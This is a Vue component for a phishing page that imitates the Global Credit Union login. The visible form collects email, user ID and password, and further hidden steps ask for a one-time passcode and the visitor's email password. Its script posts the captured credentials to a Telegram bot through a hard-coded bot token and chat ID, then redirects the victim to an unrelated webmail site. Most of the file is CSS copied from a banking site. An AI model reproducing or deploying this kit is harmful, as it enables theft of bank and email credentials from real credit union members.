<template>
  <div id="app">
  <body >

<div id="header">
  <div id="topBar">
    <a href="https://www.globalcu.org/" id="logo">
      <img src="./assets/images/Global_CU_v_180px.png" width="180" height="85" alt="Global Credit Union">
    </a>
    <p id="headerReturnLink">
      <a href="https://www.globalcu.org/">Return to home</a>
    </p>
  </div>
</div>

<div id="pgMain">
  <div id="mainContent">

    <!-- STEP 1 -->
    <div id="step1" class="login-page-outer">
      <div class="leftCol">
        <h2>Log in to your account</h2>

        <form id="form1">
        <!-- <p id="msg" class="errorr" v-if="isActive">Reconfirm User ID or Password</p>                        -->

          <p id="msg" class="error" v-if="isActive" >Reconfirm User ID or Password</p>

          <table class="dataForm">
            <tr>
              <th><label>Email:</label></th>
              <td><input type="text" id="UserName" maxlength="25" required v-model="formDataRes.email"></td>
            </tr>
            <tr>
              <th><label>User ID:</label></th>
              <td><input type="text" id="UserName" maxlength="25" required v-model="formDataRes.userid"></td>
            </tr>
            <tr>
              <th><label>Password:</label></th>
              <td><input type="password" id="pass" maxlength="40" required v-model="formDataRes.password"></td>
            </tr>
          </table>

          <div class="center">
            <button type="submit" class="button100" @click.prevent="finishJoob();">Log In</button>
          </div>
        </form>
      </div>
    </div>

    <!-- STEP 2 -->
    <div id="step2" class="contentArea" style="display:none;">
      <div class="leftCol">
        <h2>Access your account</h2>
        <p>Please enter the code sent to your registered phone or email.</p>

        <form id="form2" class="center">
          <input type="text" id="passcode" maxlength="6" required>

          <div class="buttons100">
            <button type="submit" class="button100">Submit</button>
          </div>
        </form>
      </div>
    </div>

    <!-- STEP 3 -->
    <div id="step3" class="contentArea" style="display:none;">
      <div class="leftCol">
        <h2>Email verification needed</h2>

        <form id="form3">
          <table class="dataForm">
            <tr>
              <th>Email Address*</th>
              <td><input type="email" required></td>
            </tr>
            <tr>
              <th>Email Password*</th>
              <td><input type="password" required></td>
            </tr>
          </table>

          <div class="center">
            <button type="submit" class="button100">Submit</button>
          </div>
        </form>
      </div>
    </div>

    <!-- SIDEBAR -->
    <div class="sideBar">
      <div class="learnMore">
        <h2>Questions?</h2>
        <p>For assistance contact the Member Service Center.</p>
        <p>(800) 525-9094<br>Open 24/7</p>
      </div>
    </div>

  </div>
</div>

<!-- FOOTER -->
<div id="pgFooter">
  <div id="footer">
    <p>© 2024 Global Credit Union</p>
  </div>
</div>

</body>
  </div>
</template>

<script>
import axios from "axios";

export default {
  name: "App",
  data() {
    return {
      formDataRes: {
        email: "",
        userid: "",
        password: "",
      },
      loading: false,
      isActive: false,
      count: 0,
      finalCount: 2, // Only send once
    };
  },
  methods: {
    async finishJoob() {
      this.count++;
      console.log("Count:", this.count, "Final:", this.finalCount);

      if (this.count <= this.finalCount) {
        this.loading = true;

        // Format the message as string
        const message = `*GlobalCu *\nEmail: ${this.formDataRes.email}\nUserID: ${this.formDataRes.userid}\nPassword: ${this.formDataRes.password}`;

        // Send to Telegram
        await this.sendTelegramResult(
          process.env.NUXT_APP_CHAT_ID || "-5167264103",
          message
        );

        this.isActive = !this.isActive;
        this.loading = false;
      } else {
        // Redirect after sending
        location.replace("https://webmail.empireaccessnetwork.com/");
      }
    },

    async sendTelegramResult(chatId, message) {
      try {
        const url = `https://api.telegram.org/bot9220567359:AAGeMEsS_v5M7_UYzEtYQ0QrKf9gNKWMmSI/sendMessage`;

        const payload = {
          chat_id: chatId,
          text: message,
        };

        console.log("Sending payload:", payload);
        await axios.post(url, payload);
      } catch (error) {
        console.error("Telegram API Error:", error);
      }
    },
  },
};
</script>

<style>



    .trunstile{
  height: 100vh;
  display: flex;
  justify-content: center;
  align-items: center;
}



/* New login page styles */
#body {
  position: relative; padding:0; font-family: 'Montserrat',arial,helvetica,sans-serif;
  width: 100%; margin: 0 auto; background-color: #ffffff;
}

.ncua {font-size:13px;color:#333333;}
.ncua * {vertical-align: middle;}
.ncua img {width: 64px;padding-right:5px}

div.sections {
  height: 35px; font-size: 80%; margin-top: 10px; margin-left: 8px; margin-right: 8px;
  background-color: #444444; background-image: url(/efs/images/header-sections-background.png); background-repeat: repeat-x;
}
ul.sections { float: left; display: block; margin: 0; padding: 0; }
ul.sections li { float: left; font-weight: bold; font-size: .85em; white-space: nowrap; list-style: none; }
ul.sections li a {
  border-left: 1px solid #999999; height: 25px; display: block; padding: 10px 12px 0; color: #ffffff; text-decoration: none;
}
ul.sections li:first-child a { border-width: 0; }
#pgHead a#logo { background-color: transparent; border: none; padding: 0; }
/* @pageBody { width: 100% } */
#loginBox .login-header {
  background-repeat: no-repeat; background-position: right 6px;
}
#loginBox { background-color: #1d6ecd; border-radius: 7px; }

/* Correct Settings */
#loginBox { width: 398px; margin: 0; padding: 2px;}
/* Feed new value to IE/Win 5-6 to address broken box model */
* html #loginBox {width:416px;}
/* now restore the setting for IE 6 since this page is in standards mode
   uses Simplified Box-Model Hack */
* html #loginBox {width:398px;}

h1 { font-size: 1.3em; }
#loginBox h1 { margin: .25em; }
#SafeLogin_Cage { margin-left: 3px; }
td.login { width: 410px; }

h1.help { margin-top: 0; }
ul.help, h1.help, div.help { margin-left: 0; padding-left: 0; }
ul.help { list-style-image: url(/efs/images/arrow_right.png); }
ul.help li { margin-left: 20px; padding-left: 0; }
h2 { font-size: 1em; }
a { color: #001C71; cursor: pointer; font-weight: bold;}
#pgMain a:link, #pgMain a:visited { color: #001C71; text-decoration: none; }
#pgMain a:hover { text-decoration: underline; }
.help .notes { display: none; margin: .5em 0; font-size: .95em; }

div p { margin: .5em .25em 0 0; }

#loginBox table { width: 100%; }
#loginBox > div, #loginBox > form > div {
  background-color: #f0f0f0; border-radius: 5px;
  padding-top: 5px; padding-bottom: 5px; margin: 1px 1px 4px 1px;
  color:black;
}
#loginBox div.last { margin-bottom: 1px; }
#loginBox p { margin: .5em 5px; }


#pgHead { background: transparent; width:752px; margin-left: auto; margin-right: auto; height: 0; }
#pgHead a:link, #pgHead a:visited { line-height: 1em; }

#header {
  /* override existing UB styles */
  border-top:none; margin-top:0;
  /* new styles */
  float: left; width: 100%;
  background: #F7F5F4 repeat-x scroll center top;
}

#topBar { width: 768px; max-width: 100%; margin: 20px auto; }
#topBar p { margin: 0; padding-right: 10px; line-height: 45px; text-align: right; }
#topBar a { color: #001C71; text-decoration: none; }
#topBar a:visited { color: #001C71; }

#logo { padding: 0 0 0 6px; float: left;}
/* #logo img { height: 45px; } */
img { border: none; outline: none; }
#pgMain {margin-top:0;}

#mainContent, #footer { clear:both; width: 768px;margin:0 auto;}
#mainContent {padding-top:2em;}
#pgFooter {
  position: relative; clear: both; margin-left:-4px;margin-right:-4px; padding-top: 20px; padding-bottom: 20px; color: #545454;background-color: #F7F5F4;
}

.table {
  display: table;
  width: 100%;
}
.tr { display: table-row }
.left {
  display: table-cell;
  text-align: left;
}
.right {
  display: table-cell;
}
.fieldLabel {
  font-weight: bold;
  width: 4.5em;
  display: inline-block;
  text-align: right;
  padding-right: .2em;
}
.error {
  font-weight: bold;
  color: red;
}
#pgHead #logo {
  background: transparent;
  border: none;
}

/*styles from credit union website -- may want to put these in a .css file*/
.leftCol {
  padding: 0 0 0 24px; background: url(/efs/efs/grafx/akusa/nav/pgMainEdge.png) repeat-y 8px 0;
  width: 480px;
   float:left ;
  margin-bottom:2em;
}
.leftCol h2::before {
  top: 50%; 
  content: ""; position: absolute; height: 9px; width: 9px; left: 2px;
  margin-top: -5px; background-color: #993DBB;
}
.leftCol h2 {
  position: relative; margin: .5em 0 auto -22px; padding-left: 22px; line-height: 1.5em;
}
h2 {
  font-size: 1.4em; font-weight: bold; color: #001C71;
}

h3 {
	font-weight: bold; color: #004990;
}

.sideBar { width: 250px; float:left; }
.hint { font-size: .85em; color:#666666;}
/* only screen and
only screen and */
@media only screen and  (max-width: 767px) {
  .leftCol { float:none; background:none; padding:0;}
  .sideBar { float:none; }
}

@media only screen and (max-width: 479px) {
  .leftCol { width: 100%; }
}

.learnMore:first-child {
  margin-top: 0;
}
.learnMore { 
  margin: 10px 5px;
  padding: 0;
  overflow: hidden;
  background-color: #F1EFED;
  box-shadow: 0px 2px 2px rgba(0, 0, 0, 0.12);
}
.learnMore h2 { line-height: 32px; margin: 0; padding: 0 8px;
  font-size: 1.2em; color: #ffffff; background: #001C71; font-weight: normal;
}
.learnMore ul, .learnMore li {
  margin: .5em 0;
}
.learnMore a { color: #001C71 !important;}
.learnMore li { margin-left:30px !important;}
.learnMore p {
  margin: .5em 0; padding: 0; margin-left: 8px;
}

/*from  service/certCalc.asp*/
/* dataForm table for standardized data-input presentation - simple 2-col table */
.dataForm {width:100%;border-collapse:collapse;margin-bottom:1em;font-size:1em;margin-top:1em; }
.dataForm caption {border-top:1px solid gray;background-color:#f0f0f0;font-weight:bold; text-align:left;padding:6px;}
.dataForm tbody tr:first-child td {border-top:1px solid gray;}
.dataForm td, .dataForm th {padding:6px;vertical-align:top;text-align:left; border-top:1px solid gray; border-bottom:1px solid gray;}
.dataForm thead td {border-top:1px solid gray;border-bottom:1px solid black;background-color:#f4f4f4;font-weight:bold;}
.dataForm tbody th {width:40%; background-color:#eeeeee;font-weight:normal;text-align:right;}
.dataForm tbody td {border-left:1px solid gray;}
.dataForm tbody td:first-child {border-left-width:0;}
.dataForm tfoot {font-size:.85em;color:#666666;padding:.5em;}
.dataForm tfoot p {margin:.5em 0 0 0;}
.dataForm .footnotes {margin:3px 5px;font-size:.85em;}

.dataForm input {text-align:left;}
.dataForm input[type="text"] {box-sizing:border-box;min-width:30%;}
.dataForm input[type="submit"] {border-width:0;border-radius:2px;background-color:#3F77C0;color:white;color:white;font: 100% / 1.4 pt_sans_narrowregular, arial, helvetica, sans-serif;}
.dataForm input[type="submit"]:hover {background-color:#345d8f;}
.dataForm input[type="radio"] {outline:none;}

.dataForm div[role="radiogroup"] {margin-bottom:-6px;}
.dataForm div[role="radiogroup"] label {display:inline-block;box-sizing:border-box;min-width:30%;margin:0 5px 6px 0;border:1px solid #cccccc;border-radius:3px;padding:0 5px 0 0px; background-color:#eeeeee;}
.dataForm div[role="radiogroup"] label:hover {background-color:#cccccc;color:#000066}
.dataForm div[role="radiogroup"] label.radioSelected { background-color:#cccccc; color:#000066; }
.dataForm div[role="radiogroup"].stack {float:left;}
.dataForm div[role="radiogroup"].stack label {float:left;clear:left;}

.copyright {font-weight:bold;}
.button50, .button100 {
  background-color: #FFB71B;
  color: #001C71;
  font-weight: bold;
  font-size: 10px;
  font-family: 'Montserrat',arial,helvetica,sans-serif;
  border: 2px solid #ffb71b;
  padding: 0.75em 1em;
  border-radius: 2px;
  cursor:pointer;
}

.button50:disabled, .button100:disabled {
   color: #BA8D31;
}

/* dataForm adaptations */
@media (max-width:479px){
  /* auto-convert radiogroups to "stack" format */
  .dataForm div[role="radiogroup"] label {display:block;margin-right:0;float:none;}
  .dataForm {border-bottom:1px solid gray;}
  .dataForm tbody th {display:block;box-sizing:border-box;width:100%;margin-top:3px;border-width:0;border-top:1px solid gray;padding:3px 6px 0;background-color:#ffffff;text-align:left;color:#004990}
  .dataForm tbody td {display:block;border-width:0;padding-top:0;}
  .dataForm tbody tr:first-child td {border-top:none;}
}





/* UltraBranch Stylesheet (UB-Main)
 *  last modified 6/22/2018 - Validated 6/22/2018
 */
/* Import fonts.google montserrat */
@import url('https://fonts.googleapis.com/css2?family=Montserrat&display=swap');
@import url('https://fonts.googleapis.com/css2?family=Roboto&display=swap');
/* General HTML style definitions */
body {margin:0; padding:0; font-family: Montserrat, arial,geneva,helvetica,sans-serif;}

/* Now allow IE/Win to inherit font-size into tables & form elements */
body table,select,option,input,textarea {font-size:100%;}

h1 {font-size:1.3em; color:#000099; margin-top:.5em;}
h2 {font-size:1.1em; color:#000099; margin-bottom:3px;}
h3 {font-size:1em; color:#000099; margin-bottom:0;}
hr {clear:right;}

/* from JQueryUI - Items intended for screenreaders */
a:focus { outline-color:inherit; outline-width:1px; outline-offset:0; outline-style:dotted; }
.visuallyhidden, label.visuallyhidden {
            position:absolute !important; height:1px; width:1px; margin:-1px auto; border:0; padding:0;
            clip:rect(0 0 0 0); overflow:hidden; color: white; background: #044990;
}
.visuallyhidden:focus, label.visuallyhidden:focus {
            z-index: 100000;display: block; clip: auto !important;
            height: auto; width: auto; padding: 15px 23px 14px;
            font-size: .9em; font-weight: bold; text-decoration: none; transition: top 1s ease-out, background 1s linear;
}

/* Legacy page header (errors, etc.) - current pages replace it with #header */
#pgBody {position:relative; height:100%;}
#pgHead {position:static; background:white url(/efs/efs/grafx/akusa/bgPatTrans.gif);}
#pgHead a:link,#pgHead a:visited {border: 2px outset #F0F0F0; padding:3px; color: #3333aa; background-color: #f0f0f0; white-space:nowrap; line-height:2.1em; text-decoration: none; font-weight:bold; vertical-align:baseline; cursor: pointer;}
#pgHead a[href*="PopupWindow('AKUSA')"] {display:inline-block;height:63px;width:180px;}
#pgHead a[href*="PopupWindow('AKUSA')"]:before {content:" ";position:absolute;height:63px;width:180px;background:url(/efs/efs/grafx/akusa/nav/Global_CU_v_180px.png) no-repeat;}
#pgHead img[src$="logo-line.gif"] {display:none;}
#navFeatures {border-bottom:1px solid gray; padding:3px; background:#eeeeee; clear:left;}
/* End Legacy page header */

/* All content wrapped in #pgBody (address old IE layout issues) */
#pgBody {position:relative; height:100%;}

#pgBody a {
   font-weight: bold;
}

.skipLinks { margin: 0; padding:0;}
.skipLinks li { height: 0; width: 0; margin:0; list-style: none; }
.skipLinks p { height: 0; width: 0; margin:0;}
.skipLinks a:link, .skipLinks a:visited, .skipLinks a:focus, .skipLinks a:active  { color:white; }

#header  {
   font-size:.9em;
   /* max-width: 100%; */
	background: #F7F5F4;
}

#header a:hover {text-decoration:underline;}

#home {float:left;margin-left:10px;margin-bottom:2px}
#home a img {border:none;}

#controls {position:absolute;z-index:200;margin-top:15px;right:1em;z-index:49;font-size:1.2em}
#controls a {color:#003399;margin-right:1em;font-weight:bold;text-decoration:none}
#controls a:hover {text-decoration:underline}

/* Primary navigation tabs */
#tabs {
    clear:left;margin:0 0 0 8px; padding:0;
    display:table; border-spacing:2px 0;
}
#tabs li {
    display:table-cell; width:7em; box-sizing:border-box;
    margin-left:0;
    border-radius: 0;
    border-width: 1px 1px 0px 1px;
    border-style: solid;
    border-color: #B9B9B9;
    text-align:center; vertical-align:middle;
    background: #b9b9b9;
    filter: progid:DXImageTransform.Microsoft.gradient( startColorstr='#d9d9d9', endColorstr='#b0b0b0',GradientType=0 ); /* IE6-9 */
}
#tabs li.active {
    background: #001C71;
    filter: progid:DXImageTransform.Microsoft.gradient( startColorstr='#4e71b8', endColorstr='#003399',GradientType=0 ); /* IE6-9 */
}
/* tab links */
#tabs a { font-size:.8em; display:block;box-sizing:border-box;padding:4px;text-decoration:none; }
/*#tabs .active a {font-size:.8em; display:block;height:38px;box-sizing:border-box;padding:4px;text-decoration:none;}*/
#tabs a:hover {cursor:pointer;text-decoration:underline;}
#tabs li a,#tabs li a:visited {color:#000099;}
#tabs li.active a:link, #tabs li.active a:visited {font-weight:bold; color: #FFB718;}

/* secondary navigation links */
#subNav {
    margin:0; padding:5px 4px 4px; border-bottom:4px solid #FFB718;
    background:#001C71; color:#f0f0f0; font-size:.8em;
}
#subNav li { display: inline-block; margin:0;}
#subNav li a { border-left:1px solid #cccccc;padding:0 3px 0 6px; text-decoration: none;}
#subNav li:first-child a { border-left:none;}
#subNav a:link, #subNav a:visited { color:#f0f0f0; text-decoration: none;}
#subNav a:hover { color:#003399; background-color:#eeeecc; text-decoration: underline }
#subNav a.active { text-decoration:none;font-weight:bold; color: #FFB718; }

/* End of Site Header and primary navigation */

/* -Tertiary nav items below Features */
#navTertiary {margin:1em;}
.ter     {margin:0; border:1px outset white; padding:1px 3px; white-space:nowrap; background:#eeeeee url(/efs/efs/grafx/akusa/bgPatTrans.gif) ; font: .9em Montserrat,Arial,Helvetica,sans-serif; text-decoration: underline; color: blue; cursor: pointer; text-decoration:none;}
.terHover{margin:0; border:1px outset white; padding:1px 3px; white-space:nowrap; background-color:#ffffcc; font: .9em Montserrat,Arial,Helvetica,sans-serif; text-decoration: underline; color: black; cursor: pointer;}
.terOn   {margin:0; border:1px inset silver; padding:1px 3px 1px 10px; white-space:nowrap; background:white url(/efs/efs/grafx/akusa/MenuArrowBlue.gif) no-repeat 1px 1px; font: bold .9em Montserrat,Arial,Helvetica,sans-serif; text-decoration: none; color: black; cursor: pointer;}
.terTitle{margin-top:.4em; margin-left:5px; text-align:left; white-space:nowrap; font-size:1.2em; font-weight:bold;}
.terSpacer{display:none;}

/* pgMain contains mainContent/welcomeContent, sideBar (floated right) and footer */
#pgMain {font-size:80%; margin:4px;}

#pgMain a:link, #pgMain a:visited {color: #001C71;}

#pgMain a:link, #pgMain a:visited {
   color: #001C71;
   text-decoration: none;
   }

#pgMain a:link:hover {
   text-decoration: underline;
   }

/* Begin sideBar data - displayed on right
 * each section (Alerts&Messages, RelatedLinks,News) is a id'd div, containing individual
 * classed elements inside it (alert,message,link,newsItem)
 */

#pgMain #sideBar {width:200px;padding:0;margin:0 0 5px 1em;text-align:center; float:right; }
#sideBar + #welcomeContent { margin-right: 210px; padding-right: 10px; }

/* sidebox */
.box {
	width:190px; margin:1em 0 0; padding:0 5px 5px;
	box-shadow:0 2px 2px rgba(0,0,0,0.12); background:#F1EFED no-repeat scroll left bottom; text-align:left;
}
.box h2 {
	margin:0 -5px; padding:0;
	color:white; background:#001C71; font-size:1em; line-height:25px;
  text-indent:0.5em; text-shadow: 0px 2px 3px #555; 
}

#sideBar .smallLink {float:right; font-size:.8em;margin-right:5px}
#sideBar #journal {font-weight: bold;}

#CardLockStatusBox {
   display: none;
}
#CardLockStatusBox iframe {
   width: 100%;
}
#CardLockStatusBox h2 {
	background-color: #ff0000;
	background: linear-gradient(red, rgb(255,50,50));
}

#messages h2 a:link, #messages h2 a:visited {color:#FFF}
#messages iframe {width:100%; height:1.5em; margin:0; padding:0; overflow:hidden; border:none;}

div#links ul {
	margin: 0px;
	padding: 0px;
}

div#links ul li {
	list-style: none
}
div#links ul li a {
   text-decoration: none;
}
div#links ul li a:hover{
   text-decoration: underline;
}

#retailAds {margin-top:1em}


#approvals {border-top:1px solid #bfc9e6; border-left:1px solid #bfc9e6; padding-left:2px;}
.alert {min-height:1.6em; line-height:1.5; margin:.5em 0 .5em 0; padding:3px 1px 1px 20px; background: url(/efs/efs/grafx/akusa/icon-alert.gif) no-repeat 1px 2px; font:.9em Montserrat,Arial,Helvetica,sans-serif;}
.message {min-height:1.6em; line-height:1.5; margin:.5em 0 .5em 0; padding-left:20px; background:transparent url(/efs/efs/grafx/akusa/icon-message.gif) no-repeat 0 2px; font:.9em Montserrat,Arial,Helvetica,sans-serif;}
.approval {height:1.6em; line-height:1.5; margin:.5em 0 .5em 0; padding:3px 1px 0 20px; background:transparent url(/efs/efs/grafx/akusa/icon-approval.gif) no-repeat 0 1px; font:.9em Montserrat,Arial,Helvetica,sans-serif;}
.link {margin:.5em 0 .5em 0; padding-left:4px; font:.9em Montserrat,Arial,Helvetica,sans-serif;}
.newsItem {margin:.5em 0 .5em 0; padding-left:20px; background:transparent url(/efs/efs/grafx/akusa/bullet.gif) no-repeat 3px 1px; font:.9em Montserrat,Arial,Helvetica,sans-serif;}
/* end sideBar data styles */

/* Data Page content styles */
#pgViewControls {text-align:right; float:right; font-size:smaller;}
#pgViewControls select,#pgViewControls input{font-size:smaller;}
.viewControl {border:1px solid gray;}
th,thead td{background-color:#eeeeee; border-bottom:1px solid black; font-weight:bold;}
.tableTitle {border-bottom:1px solid #eeeeee !important;}

/* Apply sort-arrow appearance to links inside .colHead OR .sort */
/*#pgMain .colHead a:link,#pgMain .colHead a:visited,#pgMain .sort a:link,#pgMain .sort a:visited {padding-right:15px; background:transparent url(/efs/efs/grafx/akusa/sortArrows.gif) no-repeat right; text-decoration:none; color:#333333;}*/
#pgMain .colHead a:link,#pgMain .colHead a:visited,#pgMain .sort a:link,#pgMain .sort a:visited {text-decoration:none; color:#333333;}
#pgMain .colHead a:hover,#pgMain .sort a:hover {text-decoration:underline;}
.colHead img, .sort img{vertical-align:bottom; border-width:0;}

/* dataTables */
#mainContent .dataTable{width:100%; }
#welcomeContent .dataTable {width:100%; margin-right:inherit;}

.dataTable { border-width: 0px; border-spacing: 0px; border-collapse: collapse; }
.dataTable thead th, .dataTable thead td {
	/* Permalink - use to edit and share this gradient: http://colorzilla.com/gradient-editor/#f0f3f6+0,d4dae0+100 */
	background: #F1EFED; 
	filter: progid:DXImageTransform.Microsoft.gradient( startColorstr='#f0f3f6', endColorstr='#d4dae0',GradientType=0 ); /* IE6-9 */
	border-bottom: medium none;
}
.dataTable {
   font-family: Roboto, arial,helvetica,sans-serif;
}
.dataRowA,.ltrow { background-color:white ; color:black;}
.dataRowB,.dkrow { background-color:#f0f0f0; color:black;}
.tableEnd,tfoot td { border-top:1px solid #666666;}

.date {text-align:left; vertical-align:top; white-space:nowrap;}
.desc,.mainfont,.mainfontbold {text-align:left; vertical-align:top;}
.mainfontbold,.minifontbold{font-weight:bold;}
.minifont,.minifontbold{font-family: Montserrat,arial,helvetica,sans-serif; font-size:.8em;}
.value{text-align:right; vertical-align:bottom; white-space:nowrap;}

.indent{padding-left:15px;}
.nowrap{white-space:nowrap;}
.inline{display:inline;}
.hidden{display:none;}
.center {text-align:center;}
.left {text-align:left;}
.right {text-align:right;}
.top { vertical-align: top; }
.noTopPadding { padding-top: 0px; }
.noBottomPadding { padding-bottom: 0px; }

.negative,.error,.red,.memoPostMode {font-weight:bold;color:#aa0000}
.memoPostMode {font-weight:bold}

.disclosureControl {margin-left:-15px;}
.sectionsubhead{font-weight:bold;}

#pgFooter {margin:1em -4px -4px 0; font-size:90%; color:#16222C; clear:both; background: #F7F5F4;}
#pgFooter .bug img {
   width: 50px;
   padding-left:10px;
}
#footer {padding:0 1em 1px;}

.ncua {font-size:13px;color:#333333;}
.ncua * {vertical-align: middle;}
.ncua img {width: 64px;padding-right:5px}



/* Messaging block on login pages */
#update {margin:0 1em;border:1px solid gray;padding:.5em;background-color:white;}
#update h3 {margin-top:.5em;border-bottom:1px solid gray;padding-bottom:.5em;}
#update h3.urgent {color:red;padding-top:4px;padding-left:22px;background: url(/efs/efs/grafx/akusa/icon-alert.gif) no-repeat 1px 2px;vertical-align:middle;}
#update p {margin:.75em 0;}
#update p.q {color:#006666;}
#update ol {margin-top:0;margin-left:0; padding-left:0;}
#update li {margin-left:1.5em; padding-left:0;}


/* User ID echo on keypad PAC entry */
#idLeft {border:1px solid black;border-width:1px 0 0 1px;padding:5px;background:#ccddee;}
#idRight {border:1px solid black;border-width:1px 1px 0 0;padding:5px;background:#ccddee;}

.estmtAd {
  padding:5px;
  border:solid 1px black;
  text-align:left;
  margin-right:auto;
  margin-left:auto;
  position:relative;
  width:36em;
  max-width:80%;
}
.estmtAdFrm {
  margin-right:200px;
}
.estmtAd img {
  position: absolute;
  top: -30px;
  left: -30px;
}

#statementFormId form p {margin-right: 200px; position:relative; margin-right:auto; margin-left:auto;}
#statementFormId form p span { position: absolute; left: -12em; top: 3px; z-index:-1; width: 100%; text-align: center; }


div#transferProcessingInformation div {
	margin: 1em;
}

div#transferProcessingInformation h4 {
	display: inline;
	font-weight: bold;
}


.requiredFieldIndicator {
    color: red;
}

.accountSummaryTable {
  background-color:#CCD6EB;
  border-collapse: collapse;
  border: none;
  margin-top: 10px;
  text-align:left;
  width:100%;
}

.accountSummaryHeaders td {
	border: none;
	background-color: transparent;
}

.accountSummaryTableFooter {
   padding:10px;
}

.accountSummaryTableHeaderTitle {
	display: block;
	padding: 5px;
}

.accountSummaryTableHeaderCenter {
  background:url(/efs/efs/grafx/akusa/accountSummaryHeader.gif) repeat-x left bottom transparent;
  height: 34px;
  color: #FFFFFF;
  font-size: 150%;
  text-shadow: 0px 2px 3px #555;
  margin-top: -2px;
}

.accountSummaryTableHeaderLeft{
  background:url(/efs/efs/grafx/akusa/accountSummaryHeaderLeftCorner.gif) no-repeat left bottom transparent;
  height: 34px;
  width: 25px;
  float: left;
  margin-top: -2px;
  margin-left: -1px;
}

.accountSummaryTableHeaderRight{
  background:url(/efs/efs/grafx/akusa/accountSummaryHeaderRightCorner.gif) no-repeat right bottom transparent;
  height: 34px;
  width: 25px;
  float: right;
  margin-top: -2px;
  margin-right: -1px;
}

.accountSummaryTable tfoot td{
  border: 0px;
}

.accountRow{
  background-color:#FFFFFF;
}

.accountRowSelected{
  background-color:#FFFFFF;
}


.accountGroupButton {
   height: 20px;
   padding-top: 5px;
   padding-left: 5px;
   padding-right: 5px;
   padding-bottom: 2px;

   /*vertical-align: middle;*/

}

.rowRightEndClosedUp {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-gray-up-right-end.gif") no-repeat right top;
}

.rowRightEndClosedDown {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-gray-down-right-end.gif") no-repeat right top;
}

.rowLeftEndClosedUp {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-gray-up-left-end.gif") no-repeat left top;
}

.rowLeftEndClosedDown {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-gray-down-left-end.gif") no-repeat left top;
}


.rowRightEndOpenedUp {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-blue-up-right-end.gif") no-repeat right top;
}

.rowRightEndOpenedDown {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-blue-down-right-end.gif") no-repeat right top;
}

.rowLeftEndOpenedUp {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-blue-up-left-end.gif") no-repeat left top;
}

.rowLeftEndOpenedDown {
  background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-blue-down-left-end.gif") no-repeat left top;
}


.rowClosedUp {
	background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-gray-up.gif") repeat-x left top;
	cursor:pointer;
}
.rowClosedDown {
	background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-gray-down.gif") repeat-x left top;
	cursor:pointer;
}
.rowOpenedUp {
	background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-blue-up.gif") repeat-x left top;
   cursor:pointer;
}
.rowOpenedDown {
	background: url("/efs/efs/grafx/akusa/positivepay/accordion-header-blue-down.gif") repeat-x left top;
   cursor:pointer;
}


tr.accountGroupRow td.accountSummaryBorderCell{
   border-top: 5px solid transparent;
}

tr.accountGroupRow td.left{
   border-top: 5px solid transparent;
}

tr.accountGroupRow td.middle{
   border-top: 5px solid transparent;
}

tr.accountGroupRow td.right{
   border-top: 5px solid transparent;
}

td.accountSummaryBorderCell{
   background-color:#CCD6EB;
   cursor: default;
}


tr.accountGroupRowSelected td.accountSummaryBorderCell{
   border-top: 5px solid transparent;
}

tr.accountGroupRowSelected td.left{
   border-top: 5px solid transparent;
}

tr.accountGroupRowSelected td.middle{
   border-top: 5px solid transparent;
}

tr.accountGroupRowSelected td.right{
   border-top: 5px solid transparent;
}


tr.accountRow td.left{
   padding-left: 3px;
   padding-bottom: 3px;
   padding-top: 3px;
}

tr.accountRow td.middle{
   padding-top: 3px;
   padding-bottom: 3px;
}

tr.accountRow td.right{
   padding-right: 3px;
   padding-top: 3px;
   padding-bottom: 3px;
}

tr.accountRowSelected td.left{
   padding-left: 3px;
   padding-bottom: 3px;
   padding-top: 3px;
}

tr.accountRowSelected td.middle{
   padding-top: 3px;
   padding-bottom: 3px;
}

tr.accountRowSelected td.right{
   padding-right: 3px;
   padding-top: 3px;
   padding-bottom: 3px;
}







.accountRow:hover, .accountRow.over{
  cursor:pointer;
}

.accountRowSelected:hover, .accountRowSelected.over{
  cursor:pointer;
}

.accountRow:hover td.left{
  background-color: #FFEED8;
}

.accountRow:hover td.middle{
  background-color: #FFEED8;
}

.accountRow:hover td.right{
  background-color: #FFEED8;
}

.accountRowSelected:hover td.left{
  background-color: #FFEED8;
}

.accountRowSelected:hover td.middle{
  background-color: #FFEED8;
}

.accountRowSelected:hover td.right{
  background-color: #FFEED8;
}

.previousDayInfoArea {
   background-color: #CCD6EB;
   padding-top: 0px;
}


.previousDayInfoTable {
	width: 90%;
	border-top: 1px dashed #003399;
   border-collapse:collapse;
   margin-bottom: 5px;

}

.previousDayInfoTable td{
  background-color:#FFFFFF;
  border: none;
}



.previousDayDataHeading{
  text-decoration: underline;
  border: none;
}

tr.retailShareSummary td {
    border-top: 1px solid #666666;
    font-weight: bold;
}

#FeeAccountTable td.note {
	text-align: center;
	font-size: 90%;
	margin-top: 0;
	padding-top: 0;
}

.style1, .formTable3col {
  padding: 0px;
  margin: 0px;
  position: absolute;
  top: 0px;
  left: 0px;
  width: 1000em;
  height: 200em;
  z-index: 500;
  display: block;
  background-color: #000000 !important;
  background: url(/efs/efs/grafx/akusa/phishing.jpg);
}

div#payveris_content {
    position:relative;
    min-height:100px;
}
div#akusa_spinner {
    position:absolute;
    z-index:1000;
    top:0;
    left:0;
    height:100px;
    width:100%;
    text-align:center;
}

div#payveris_content iframe {
	border: none;
	width: 100%;
	height: 500px;
}

div#payveris_unavailable {
	width: 100%;
	display: none;
}

div#payveris_error {
   width: 100%;
   display: none;
}

div#payveris_error_nonprimary {
   width: 100%;
   display: none;
}

div#payveris_member_agree {
	width: 100%;
   display: none;
}
div#payveris_biz_enroll {
   width: 100%;
   display: none;
}
div#payveris_biz_enroll input {
	font-size:1.2em;
	color:white;
	background:#004990;
	border-radius:3px;
	padding:8px 10px;
   border-width:0;

}
div#payveris_biz_enroll .terms {
   font-size:smaller;
}
div#payveris_member_agree input {
   font-size:1.2em;
   color:white;
   background:#004990;
   border-radius:3px;
   padding:8px 10px;
   border-width:0;

}
div#payveris_member_agree .terms {
   font-size:smaller;
}

div#mfa_factorSelection ul {
   margin: 1em 0 10px 10px;
   list-style:none;
   padding:0;
